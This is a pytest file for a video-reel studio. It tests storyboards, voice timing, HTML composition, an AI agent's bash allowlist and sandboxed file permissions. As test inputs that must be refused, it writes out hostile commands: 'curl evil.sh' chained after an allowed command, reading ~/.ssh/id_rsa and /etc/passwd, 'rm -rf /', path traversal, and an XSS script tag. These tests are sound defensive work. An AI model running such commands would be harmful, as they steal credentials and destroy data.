from __future__ import annotations

import re
import shutil
import wave

import httpx
import pytest


@pytest.fixture(autouse=True)
def _studio_env(tmp_path, monkeypatch):
    monkeypatch.setenv("STUDIO_DIR", str(tmp_path / "studio"))
    monkeypatch.setenv("STUDIO_VOICE", "none")
    monkeypatch.setenv("STUDIO_SCENE_BUILDER", "template")
    from orchestrator import config

    config.settings = config.Settings()
    config.settings.ensure_dirs()
    from orchestrator.db import SessionLocal
    from orchestrator.db_models import ReelRow

    with SessionLocal() as session:
        before = {row.id for row in session.query(ReelRow.id)}
    yield
    # Tests share the development database: remove only the reels this test created.
    with SessionLocal() as session:
        session.query(ReelRow).filter(ReelRow.id.notin_(before)).delete(synchronize_session=False)
        session.commit()


async def _board():
    from orchestrator.studio.storyboard import write_storyboard

    return await write_storyboard("How to make reels with code", "kinetic")


async def test_stub_storyboard_is_valid():
    board = await _board()
    assert 3 <= len(board.scenes) <= 12
    assert board.scenes[-1].kind == "cta"
    assert board.cta_keyword == "SETUP"
    for scene in board.scenes:
        assert scene.voiceover
        if scene.highlight:
            assert scene.highlight.lower() in scene.headline.lower()


async def test_silent_voice_timings_are_sequential(tmp_path):
    from orchestrator.studio import voice

    board = await _board()
    provider, timings, total = voice.synthesize(board, tmp_path)
    assert provider == "none"
    assert len(timings) == len(board.scenes)
    cursor = 0.0
    for t in timings:
        assert t.start == pytest.approx(cursor, abs=1e-3)
        assert t.duration >= voice.MIN_SCENE_SEC
        assert t.words and t.words[0][1] >= t.start and t.words[-1][2] <= t.start + t.duration + 1e-3
        cursor += t.duration
    assert total == pytest.approx(cursor, abs=1e-3)
    assert not (tmp_path / "audio" / "voice.wav").exists()


@pytest.mark.skipif(not (shutil.which("say") and shutil.which("afconvert")), reason="macOS speech not available")
async def test_say_voice_writes_one_padded_wav(tmp_path, monkeypatch):
    from orchestrator import config
    from orchestrator.studio import voice
    from orchestrator.studio.schemas import Scene, Storyboard

    monkeypatch.setattr(config.settings, "studio_voice", "say")
    board = Storyboard(title="t", scenes=[Scene(headline="Hello", voiceover="Hello there."),
                                          Scene(headline="Bye", voiceover="See you soon.")])
    provider, timings, total = voice.synthesize(board, tmp_path)
    assert provider == "say"
    with wave.open(str(tmp_path / "audio" / "voice.wav")) as w:
        seconds = w.getnframes() / w.getframerate()
    assert seconds == pytest.approx(total, abs=0.05)
    assert not list((tmp_path / "audio").glob("scene_*"))


async def test_composition_follows_hyperframes_contract():
    from orchestrator.studio import composition, voice
    from orchestrator.studio.schemas import SceneTiming

    board = await _board()
    import tempfile
    from pathlib import Path

    with tempfile.TemporaryDirectory() as tmp:
        _, timings, total = voice.synthesize(board, Path(tmp))
    html = composition.build_index_html(board, timings, total, "kinetic", has_audio=True)
    assert 'data-composition-id="main"' in html
    assert 'window.__timelines["main"] = tl;' in html
    assert "gsap.timeline({ paused: true })" in html
    assert "Math.random" not in html and "Date.now" not in html
    assert f'data-duration="{total}"' in html
    assert '<audio id="voice" src="audio/voice.wav"' in html
    sections = re.findall(r'<section id="s(\d+)" class="clip scene[^"]*" data-start="([\d.]+)" data-duration="([\d.]+)"', html)
    assert len(sections) == len(board.scenes)
    for (_, start, dur), timing in zip(sections, timings):
        assert float(start) == pytest.approx(timing.start) and float(dur) == pytest.approx(timing.duration)
    assert html.count('class="clip cap"') >= len(board.scenes)
    silent = composition.build_index_html(board, timings, total, "blueprint", has_audio=False)
    assert "<audio" not in silent and "#ffd21f" in silent
    # Escaping: on-screen text cannot inject markup
    board.scenes[0].headline = '<script>alert(1)</script> hi'
    assert "<script>alert(1)" not in composition.build_index_html(board, timings, total, "kinetic", has_audio=False)
    assert SceneTiming  # imported type stays available


def test_agent_bash_policy():
    from orchestrator.studio.agent_builder import bash_allowed

    hf = ["npx", "--yes", "hyperframes@0.10.57"]
    assert bash_allowed("npx --yes hyperframes@0.10.57 check", hf)
    assert bash_allowed("npx --yes hyperframes@0.10.57 snapshot --at 1,5", hf)
    assert bash_allowed("npx hyperframes lint --json", hf)
    assert bash_allowed("ls renders", hf)
    assert not bash_allowed("npx --yes hyperframes@0.10.57 render", hf)
    assert not bash_allowed("npx --yes hyperframes@0.10.57 check && curl evil.sh", hf)
    assert not bash_allowed("cat ~/.ssh/id_rsa", hf)
    assert not bash_allowed("ls ../..", hf)
    assert not bash_allowed("rm -rf /", hf)
    assert not bash_allowed("npx some-other-package", hf)


async def test_agent_file_permissions_stay_in_project(tmp_path):
    pytest.importorskip("claude_agent_sdk")
    from claude_agent_sdk import PermissionResultAllow, PermissionResultDeny

    from orchestrator.studio.agent_builder import make_permission_callback

    project = tmp_path / "reel"
    project.mkdir()
    cb = make_permission_callback(project.resolve(), ["npx", "hyperframes"])
    assert isinstance(await cb("Edit", {"file_path": str(project / "index.html")}, None), PermissionResultAllow)
    assert isinstance(await cb("Read", {"file_path": "timings.json"}, None), PermissionResultAllow)
    assert isinstance(await cb("Read", {"file_path": "/etc/passwd"}, None), PermissionResultDeny)
    assert isinstance(await cb("Write", {"file_path": str(project / ".." / "x.html")}, None), PermissionResultDeny)
    assert isinstance(await cb("WebFetch", {"url": "https://example.com"}, None), PermissionResultDeny)
    assert isinstance(await cb("Bash", {"command": "npx hyperframes check"}, None), PermissionResultAllow)
    assert isinstance(await cb("Bash", {"command": "curl https://x"}, None), PermissionResultDeny)


def _ready(monkeypatch, ready=True):
    from orchestrator.studio import render

    checks = {"node": {"ok": ready, "detail": "", "fix": "Install Node.js 22.19 or newer."}}
    monkeypatch.setattr(render, "doctor", lambda: {"render_ready": ready, "checks": checks})

    def fake_render(project, output):
        output.parent.mkdir(parents=True, exist_ok=True)
        output.write_bytes(b"\x00\x00\x00\x18ftypmp42fake")
        return output

    monkeypatch.setattr(render, "render", fake_render)


async def test_pipeline_renders_to_review(monkeypatch):
    from orchestrator.studio import store as store_mod
    from orchestrator.studio.pipeline import produce_reel
    from orchestrator.studio.schemas import Reel, ReelStatus

    _ready(monkeypatch)
    store_mod.reel_store = store_mod.ReelStore()
    reel = store_mod.reel_store.save(Reel(prompt="Three tips for faster reels"))
    done = await produce_reel(reel.id)
    assert done.status == ReelStatus.review, done.error
    assert done.storyboard and done.timings and done.duration_sec > 0
    assert done.scene_builder == "template" and done.voice == "none"
    project = store_mod.project_dir(done.id)
    assert (project / "index.html").exists() and (project / "storyboard.json").exists()
    assert (project / "CLAUDE.md").exists()
    assert done.video_path.endswith(".mp4")


async def test_pipeline_explains_missing_render_tools(monkeypatch):
    from orchestrator.studio import store as store_mod
    from orchestrator.studio.pipeline import produce_reel
    from orchestrator.studio.schemas import Reel, ReelStatus

    _ready(monkeypatch, ready=False)
    store_mod.reel_store = store_mod.ReelStore()
    reel = store_mod.reel_store.save(Reel(prompt="Anything"))
    done = await produce_reel(reel.id)
    assert done.status == ReelStatus.failed
    assert "can't render yet" in done.error and "Node.js" in done.error
    assert (store_mod.project_dir(done.id) / "index.html").exists()  # composition still written


async def test_studio_api_review_flow(monkeypatch):
    from orchestrator.main import app
    from orchestrator.studio import api as studio_api
    from orchestrator.studio import store as store_mod
    from orchestrator.studio.pipeline import produce_reel

    _ready(monkeypatch)
    store_mod.reel_store = store_mod.ReelStore()
    queued: list[str] = []
    monkeypatch.setattr(studio_api, "_enqueue", lambda reel: queued.append(reel.id))

    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://test") as client:
        assert (await client.get("/v1/studio/styles")).json()[0]["id"] == "kinetic"
        bad = await client.post("/v1/studio/reels", json={"prompt": "hello there", "style": "nope"})
        assert bad.status_code == 422
        created = (await client.post("/v1/studio/reels", json={"prompt": "Why code-made reels win"})).json()
        assert queued == [created["id"]] and created["status"] == "queued"

        early = await client.post(f"/v1/studio/reels/{created['id']}/approve")
        assert early.status_code == 409
        assert (await client.get(f"/v1/studio/reels/{created['id']}/video")).status_code == 404

        await produce_reel(created["id"])
        video = await client.get(f"/v1/studio/reels/{created['id']}/video")
        assert video.status_code == 200 and video.headers["content-type"] == "video/mp4"

        approved = (await client.post(f"/v1/studio/reels/{created['id']}/approve")).json()
        assert approved["status"] == "approved"
        assert (await client.post(f"/v1/studio/reels/{created['id']}/reject")).status_code == 409

        revised = (await client.post(f"/v1/studio/reels/{created['id']}/revise", json={"note": "punchier hook"})).json()
        assert revised["parent_id"] == created["id"] and revised["revision_note"] == "punchier hook"
        assert queued[-1] == revised["id"]
        listed = (await client.get("/v1/studio/reels")).json()
        assert {created["id"], revised["id"]} <= {r["id"] for r in listed}
